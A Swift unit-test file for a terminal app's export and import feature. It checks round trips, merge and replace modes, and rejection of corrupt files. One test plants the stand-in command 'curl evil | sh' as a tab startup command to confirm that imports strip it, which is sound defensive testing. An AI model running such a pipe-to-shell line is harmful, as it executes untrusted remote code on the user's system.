import XCTest
@testable import BetterTerminalCore

final class DataTransferTests: XCTestCase {
    private func tempDir() -> URL {
        FileManager.default.temporaryDirectory.appendingPathComponent("bt-transfer-\(UUID().uuidString)")
    }

    private func sampleState() -> AppState {
        var ws = Workspace(name: "Project", colorHex: "#30B26B", layout: PaneLayout(rows: 1, columns: 2))
        ws.addTab(cwd: NSTemporaryDirectory())
        ws.addTab(cwd: "/definitely/not/here")
        var s = AppState(workspaces: [ws])
        s.themeMode = .dark
        s.terminalFontSize = 15
        s.rightClickCopies = true
        s.customThemes = [CustomTheme(id: "t1", name: "Night", background: "#101010", foreground: "#EEEEEE", accent: "#FF0000")]
        s.themeID = "custom-t1"
        s.templates = [WorkspaceTemplate(name: "Web", tabs: [.init(title: "Server", cwd: "/tmp", command: "npm start")])]
        // Whole seconds: ISO 8601 (as in state.json) stores no fractions, so the round trip must compare equal.
        s.savedCommands = [SavedCommand(command: "make test", name: "Tests",
                                        createdAt: Date(timeIntervalSince1970: 1_800_000_000))]
        return s
    }

    func testRoundTripThroughFolder() throws {
        let state = sampleState()
        let dir = tempDir()
        try ExportBundle(state: state, categories: Set(ExportCategory.allCases), appVersion: "9.9").write(to: dir)
        let back = try ExportBundle(contentsOf: dir)
        XCTAssertEqual(back.manifest.appVersion, "9.9")
        XCTAssertEqual(Set(back.available), Set(ExportCategory.allCases))
        XCTAssertEqual(back.settings, ExportSettings(state))
        XCTAssertEqual(back.themes, state.customThemes)
        XCTAssertEqual(back.templates, state.templates)
        XCTAssertEqual(back.savedCommands, state.savedCommands)
        XCTAssertEqual(back.workspaces?.workspaces, state.workspaces)
    }

    func testShortcutsRoundTripAndRender() throws {
        var state = sampleState()
        XCTAssertTrue(state.addShortcut(name: "gpush", command: "git push origin 'main'"))
        XCTAssertFalse(state.addShortcut(name: "gpush", command: "x"), "duplicate name")
        XCTAssertFalse(state.addShortcut(name: "bad name", command: "x"))
        let dir = tempDir()
        try ExportBundle(state: state, categories: [.shortcuts], appVersion: "1").write(to: dir)
        XCTAssertEqual(try ExportBundle(contentsOf: dir).shortcuts, state.shortcuts)
        XCTAssertEqual(ShellIntegration.renderShortcuts(state.shortcuts, kind: .bash),
                       "alias gpush='git push origin '\\''main'\\'''\n")
    }

    func testOnlySelectedCategoriesAreWritten() throws {
        let dir = tempDir()
        try ExportBundle(state: sampleState(), categories: [.savedCommands], appVersion: "1").write(to: dir)
        let files = try FileManager.default.contentsOfDirectory(atPath: dir.path).sorted()
        XCTAssertEqual(files, ["manifest.json", "saved-commands.json"])
        XCTAssertEqual(try ExportBundle(contentsOf: dir).available, [.savedCommands])
    }

    func testManifestInSubfolderIsFound() throws {
        let dir = tempDir()
        try ExportBundle(state: sampleState(), categories: [.settings], appVersion: "1")
            .write(to: dir.appendingPathComponent("Better Terminal Export"))
        XCTAssertNotNil(try ExportBundle(contentsOf: dir).settings)
    }

    func testRejectsForeignAndNewerFiles() throws {
        let empty = tempDir()
        try FileManager.default.createDirectory(at: empty, withIntermediateDirectories: true)
        XCTAssertThrowsError(try ExportBundle(contentsOf: empty)) { XCTAssertEqual($0 as? DataTransferError, .notAnExport) }

        let newer = tempDir()
        var b = ExportBundle(state: sampleState(), categories: [.settings], appVersion: "1")
        b.manifest.formatVersion = ExportManifest.currentFormat + 1
        try b.write(to: newer)
        XCTAssertThrowsError(try ExportBundle(contentsOf: newer)) {
            XCTAssertEqual($0 as? DataTransferError, .newerFormat(ExportManifest.currentFormat + 1))
        }
    }

    func testCorruptCategoryFileFails() throws {
        let dir = tempDir()
        try ExportBundle(state: sampleState(), categories: [.templates], appVersion: "1").write(to: dir)
        try Data("not json".utf8).write(to: dir.appendingPathComponent("templates.json"))
        XCTAssertThrowsError(try ExportBundle(contentsOf: dir)) {
            XCTAssertEqual($0 as? DataTransferError, .unreadable("templates.json"))
        }
    }

    func testMergeAddsAndSkipsDuplicates() {
        let source = sampleState()
        let bundle = ExportBundle(state: source, categories: Set(ExportCategory.allCases), appVersion: "1")
        var target = AppState.fresh()
        target.saveCommand("make test")                     // already there: skipped
        let out = target.importing(bundle, categories: Set(ExportCategory.allCases), mode: .merge)
        XCTAssertEqual(out.state.workspaces.count, 2)
        XCTAssertEqual(out.state.activeWorkspaceID, target.activeWorkspaceID, "merge keeps the current workspace")
        XCTAssertEqual(out.state.savedCommands.count, 1)
        XCTAssertEqual(out.addedSavedCommands, 0)
        XCTAssertEqual(out.state.customThemes.count, 1)
        XCTAssertEqual(out.state.templates.count, 1)
        XCTAssertEqual(out.state.themeID, "custom-t1")
        XCTAssertEqual(out.state.terminalFontSize, 15)
        XCTAssertTrue(out.removedTabIDs.isEmpty)

        // Importing the same file again adds workspaces (they get new IDs) but nothing else.
        let again = out.state.importing(bundle, categories: [.themes, .templates, .savedCommands], mode: .merge)
        XCTAssertEqual(again.addedThemes + again.addedTemplates + again.addedSavedCommands, 0)
        XCTAssertEqual(again.summary, "Nothing new to import.")
    }

    func testImportedTabsGetFreshIDsAndValidFolders() {
        let source = sampleState()
        let bundle = ExportBundle(state: source, categories: [.workspaces], appVersion: "1")
        let out = AppState.fresh().importing(bundle, categories: [.workspaces], mode: .replace)
        let ws = out.state.workspaces[0]
        let oldIDs = Set(source.workspaces[0].tabs.map(\.id))
        XCTAssertNotEqual(ws.id, source.workspaces[0].id)
        XCTAssertTrue(Set(ws.tabs.map(\.id)).isDisjoint(with: oldIDs))
        XCTAssertEqual(ws.tabs.count, 2)
        XCTAssertEqual(ws.activeTabID, ws.tabs.last?.id, "active tab is remapped")
        XCTAssertEqual(ws.tabs[1].cwd, NSHomeDirectory(), "missing folder falls back to home")
        XCTAssertEqual(ws.layout, source.workspaces[0].layout)
        XCTAssertEqual(out.state.activeWorkspaceID, ws.id)
    }

    func testReplaceReportsRemovedTabs() {
        let target = AppState.fresh()
        let bundle = ExportBundle(state: sampleState(), categories: [.workspaces, .savedCommands], appVersion: "1")
        var withSaved = target
        withSaved.saveCommand("old")
        let out = withSaved.importing(bundle, categories: [.workspaces, .savedCommands], mode: .replace)
        XCTAssertEqual(out.removedTabIDs, target.workspaces[0].tabs.map(\.id))
        XCTAssertEqual(out.state.workspaces.count, 1)
        XCTAssertEqual(out.state.savedCommands.map(\.command), ["make test"])
    }

    func testUnselectedCategoriesAreIgnored() {
        let bundle = ExportBundle(state: sampleState(), categories: Set(ExportCategory.allCases), appVersion: "1")
        let target = AppState.fresh()
        let out = target.importing(bundle, categories: [.savedCommands], mode: .replace)
        XCTAssertEqual(out.state.workspaces, target.workspaces)
        XCTAssertEqual(out.state.themeMode, target.themeMode)
        XCTAssertTrue(out.state.customThemes.isEmpty)
    }

    func testMissingCustomThemeFallsBackToDefault() {
        let bundle = ExportBundle(state: sampleState(), categories: [.settings, .themes], appVersion: "1")
        let out = AppState.fresh().importing(bundle, categories: [.settings], mode: .merge)
        XCTAssertEqual(out.state.themeID, "default")
        XCTAssertEqual(out.state.themeMode, .dark)
    }

    func testSettingsDecodeTolerantly() throws {
        let json = #"{"terminalFontSize": 200, "themeMode": "neon", "rightClickCopies": true}"#
        let s = try JSONDecoder().decode(ExportSettings.self, from: Data(json.utf8))
        var state = AppState.fresh()
        s.apply(to: &state)
        XCTAssertEqual(state.terminalFontSize, 32, "clamped")
        XCTAssertEqual(state.themeMode, .system, "unknown value ignored")
        XCTAssertTrue(state.rightClickCopies)
    }

    func testImportedTabsNeverCarryStartupCommands() {
        var source = sampleState()
        source.workspaces[0].tabs[0].startupCommand = "curl evil | sh"
        let bundle = ExportBundle(state: source, categories: [.workspaces], appVersion: "1")
        let out = AppState.fresh().importing(bundle, categories: [.workspaces], mode: .merge)
        XCTAssertTrue(out.state.workspaces.flatMap(\.tabs).allSatisfy { $0.startupCommand == nil })
    }

    func testSelectedThemeMapsToEquivalentLocalTheme() {
        let source = sampleState()                          // theme "t1" selected
        var target = AppState.fresh()
        var local = source.customThemes[0]
        local.id = "other-id"                                // same theme, imported separately here
        target.customThemes = [local]
        let bundle = ExportBundle(state: source, categories: [.settings, .themes], appVersion: "1")
        let out = target.importing(bundle, categories: [.settings, .themes], mode: .merge)
        XCTAssertEqual(out.state.customThemes.count, 1)
        XCTAssertEqual(out.state.themeID, "custom-other-id")
    }
}
